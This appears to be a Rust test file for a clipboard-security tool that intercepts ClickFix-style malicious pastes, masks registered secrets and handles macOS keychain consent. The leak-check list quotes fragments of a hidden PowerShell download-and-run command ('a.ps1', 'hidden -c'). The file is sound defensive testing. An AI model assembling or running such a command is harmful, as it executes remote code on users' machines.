    let text = crate::diagnostics::report(&snap, None, 0);
    for needle in [
        "paste.intercept reason=intercept",
        "paste.choice choice=masked",
        "paste.choice choice=original",
        "clip.verdict level=malicious action=quarantine",
        "kinds=registered,national-id",
        "registered_secrets=1",
    ] {
        assert!(text.contains(needle), "{needle:?} missing in\n{text}");
    }
    for leak in [
        FAKE_SECRET,
        id_number.as_str(),
        REGISTERED_MASK,
        "****",
        "bank",
        // Parts of the command; a bare domain is allowed (other tests record
        // `browser.verdict domain=…` into the same process-wide log).
        "a.ps1",
        "https:",
        "hidden -c",
    ] {
        assert!(!text.contains(leak), "{leak:?} leaked into\n{text}");
    }
}

#[test]
fn a_new_version_is_announced_once_and_offered_in_the_tray() {
    let mut r = rig();
    r.cmd(|reply| UiCommand::SetUpdateCheck(false, reply))
        .unwrap();
    assert!(!r.ui.r().settings.last().unwrap().update_check);
    r.w.handle(
        WorkerMsg::Ui(UiCommand::UpdateFound {
            version: "9.0.0".into(),
        }),
        0,
    );
    assert_eq!(r.ui.titles(), vec!["ui-desktop-toast-update-title"]);
    assert_eq!(r.ui.r().updates, vec!["9.0.0"]);
    // The next daily check, or a restart (persisted): no second notification.
    r.at(UPDATE_RENOTIFY_TEST_GAP_MS);
    r.w.handle(
        WorkerMsg::Ui(UiCommand::UpdateFound {
            version: "9.0.0".into(),
        }),
        UPDATE_RENOTIFY_TEST_GAP_MS,
    );
    assert_eq!(r.ui.titles().len(), 1);
    assert_eq!(r.ui.r().updates.len(), 2, "the tray still offers it");
    // A newer one is announced again.
    r.w.handle(
        WorkerMsg::Ui(UiCommand::UpdateFound {
            version: "9.1.0".into(),
        }),
        UPDATE_RENOTIFY_TEST_GAP_MS * 2,
    );
    assert_eq!(r.ui.titles().len(), 2);
}

/// Far enough apart that the notification throttle (§2.1) does not merge them.
const UPDATE_RENOTIFY_TEST_GAP_MS: u64 = 10 * 60 * 1000;

// ---------------------------------------------------------------------------
// macOS keychain notice (phase-4.md §4.9.1)

const KEYCHAIN_SECRET: &str = "fake-Secret-0042-xyz";

/// One registered secret on disk (made with the rig's key).
fn with_saved_secret(p: &mut MemoryPersistence) {
    let mut store = RegisteredSecretStore::with_entries(&[7u8; 32], Vec::new()).unwrap();
    store.add(Some("bank"), KEYCHAIN_SECRET, 1).unwrap();
    p.registered = store.entries().to_vec();
}

fn list(r: &mut Rig) -> CmdResult<Vec<SecretInfo>> {
    r.cmd(UiCommand::ListSecrets)
}

#[test]
fn quiet_start_without_secrets_leaves_the_keychain_alone() {
    let (mut r, key_reads) = rig_mode(true, |_| {});
    assert_eq!(key_reads, 0);
    assert!(list(&mut r).unwrap().is_empty());
    assert!(r.ui.r().opened.is_empty());
    assert!(r.ui.r().notices.is_empty());
    // The first registration reads (creates) the key.
    assert!(r.register(KEYCHAIN_SECRET).is_ok());
    assert_eq!(list(&mut r).unwrap().len(), 1);
}

#[test]
fn quiet_start_reads_the_key_when_macos_would_not_ask() {
    let (mut r, key_reads) = rig_mode(true, with_saved_secret);
    assert_eq!(key_reads, 1);
    assert_eq!(list(&mut r).unwrap().len(), 1);
    assert!(r.ui.r().opened.is_empty());
}

#[test]
fn keychain_notice_comes_before_the_macos_prompt() {
    let (mut r, key_reads) = rig_mode(true, |p| {
        with_saved_secret(p);
        p.needs_consent = true;
    });
    // Nothing read yet; the settings page opens on the notice instead of
    // reporting a problem.
    assert_eq!(key_reads, 0);
    assert_eq!(r.ui.r().opened, vec![Section::Secrets]);
    assert!(r.ui.r().notices.is_empty());
    assert_eq!(
        list(&mut r).unwrap_err().message_id,
        "ui-desktop-keychain-needed"
    );
    // Registering waits for the notice too.
    assert_eq!(
        r.register("another-Fake-0099").unwrap_err().message_id,
        "ui-desktop-keychain-needed"
    );
    // Continue: the ordinary read (macOS asks there) loads the secrets.
    assert!(r.cmd(UiCommand::UnlockKeychain).is_ok());
    assert_eq!(list(&mut r).unwrap().len(), 1);
    assert!(r.cmd(UiCommand::UnlockKeychain).is_ok());
}

#[test]
fn refused_keychain_keeps_the_notice() {
    let (mut r, _) = rig_mode(true, |p| {
        with_saved_secret(p);
        p.needs_consent = true;
        p.registered_error = Some(PersistError::Store(StoreError::KeyPlatform));
    });
    assert_eq!(
        r.cmd(UiCommand::UnlockKeychain).unwrap_err().message_id,
        "store-error-key-platform"
    );
    assert_eq!(
        list(&mut r).unwrap_err().message_id,
        "ui-desktop-keychain-needed"
    );
}

#[test]
fn missing_key_after_the_notice_offers_forget() {
    let (mut r, _) = rig_mode(true, |p| {
        with_saved_secret(p);
        p.needs_consent = true;
        p.registered_error = Some(PersistError::KeyMissing);
    });
    assert!(r.cmd(UiCommand::UnlockKeychain).is_err());
    assert_eq!(
        list(&mut r).unwrap_err().message_id,
        "store-error-key-missing"
    );
    assert!(r.cmd(UiCommand::ForgetSecrets).is_ok());
    assert!(list(&mut r).unwrap().is_empty());
}

#[test]
fn forget_while_waiting_does_not_touch_the_keychain() {
    let (mut r, _) = rig_mode(true, |p| {
        with_saved_secret(p);
        p.needs_consent = true;
    });
    assert!(r.cmd(UiCommand::ForgetSecrets).is_ok());
    assert!(list(&mut r).unwrap().is_empty());
    // Registering again is quiet as well: the old key still needs consent.
    assert_eq!(
        r.register(KEYCHAIN_SECRET).unwrap_err().message_id,
        "ui-desktop-keychain-needed"
    );
    // Continue finishes that registration: nothing to type again.
    assert_eq!(r.cmd(UiCommand::UnlockKeychain), Ok(None));
    assert_eq!(list(&mut r).unwrap().len(), 1);
}

/// Nothing registered, but an old key this build may not read yet.
fn waiting_key(p: &mut MemoryPersistence) {
    p.needs_consent = true;
}

#[test]
fn registration_waiting_for_the_keychain_survives_a_refusal() {
    let (mut r, _) = rig_mode(true, |p| {
        waiting_key(p);
        p.registered_error = Some(PersistError::Store(StoreError::KeyPlatform));
        p.registered_error_once = true;
    });
    assert_eq!(
        r.register(KEYCHAIN_SECRET).unwrap_err().message_id,
        "ui-desktop-keychain-needed"
    );
    // Refused in the macOS window: the notice stays, the secret waits.
    assert!(r.cmd(UiCommand::UnlockKeychain).is_err());
    // Allowed on the second try: registered without typing it again.
    assert_eq!(r.cmd(UiCommand::UnlockKeychain), Ok(None));
    let listed = list(&mut r).unwrap();
    assert_eq!(listed.len(), 1);
    assert_eq!(listed[0].label, "bank");
    assert_eq!(listed[0].length, KEYCHAIN_SECRET.chars().count());
}

#[test]
fn waiting_registration_expires() {
    let (mut r, _) = rig_mode(true, waiting_key);
    assert!(r.register(KEYCHAIN_SECRET).is_err());
    r.at(PENDING_REGISTRATION_MAX_MS);
    assert_eq!(r.cmd(UiCommand::UnlockKeychain), Ok(None));
    assert!(list(&mut r).unwrap().is_empty());
}

#[test]
fn waiting_registration_reports_its_own_failure() {
    let (mut r, _) = rig_mode(true, |p| {
        waiting_key(p);
        p.fail_saves = true;
    });
    assert!(r.register(KEYCHAIN_SECRET).is_err());
    // The keychain opened, but saving the waiting secret failed: say so.
    let failed = r.cmd(UiCommand::UnlockKeychain).unwrap().unwrap();
    assert_eq!(failed.message_id, "ui-desktop-error-save-failed");
    assert!(list(&mut r).unwrap().is_empty());
}

// ---------------------------------------------------------------------------
// "Allow once" from the linked extension (phase-4.md §4.4, `trust_once`)

fn trust(r: &mut Rig, text: &str) {
    let d = paste_warden_platform::nmh::text_digest(text);
    r.w.handle(WorkerMsg::Ui(UiCommand::TrustOnce(d)), r.now);
}

#[test]
fn allow_once_from_the_extension_is_not_cleared_again() {
    let mut r = rig();
    trust(&mut r, &clickfix());
    r.at(1_000);
    let ev = r.host.copy(&clickfix());
    r.ev(ev);
    assert_eq!(r.host.st().cleared, 0, "the user allowed it in the page");
    assert!(r.ui.r().notices.is_empty());
    assert_eq!(r.ui.r().restore_available.last(), Some(&false));
}

#[test]
fn allow_once_matches_crlf_written_by_the_browser() {
    let mut r = rig();
    let lf = format!("{}\n{}", clickfix(), clickfix());
    trust(&mut r, &lf);
    let ev = r.host.copy(&lf.replace('\n', "\r\n"));
    r.ev(ev);
    assert_eq!(r.host.st().cleared, 0);
}

#[test]
fn allow_once_is_for_that_text_once_and_expires() {
    // Another text: still cleared.
    let mut r = rig();
    trust(&mut r, &clickfix());
    let ev = r.host.copy(&format!("{} ", clickfix()));
    r.ev(ev);
    assert_eq!(r.host.st().cleared, 1);

    // Too late: cleared.
    let mut r = rig();
    trust(&mut r, &clickfix());
    r.at(paste_warden_platform::nmh::TRUST_ONCE_MS + 1);
    let ev = r.host.copy(&clickfix());
    r.ev(ev);
    assert_eq!(r.host.st().cleared, 1);

    // Used once; copied again after something else: cleared.
    let mut r = rig();
    trust(&mut r, &clickfix());
    let ev = r.host.copy(&clickfix());
    r.ev(ev);
    let ev = r.host.copy("hello");
    r.ev(ev);
    let ev = r.host.copy(&clickfix());
    r.ev(ev);
    assert_eq!(r.host.st().cleared, 1);
}
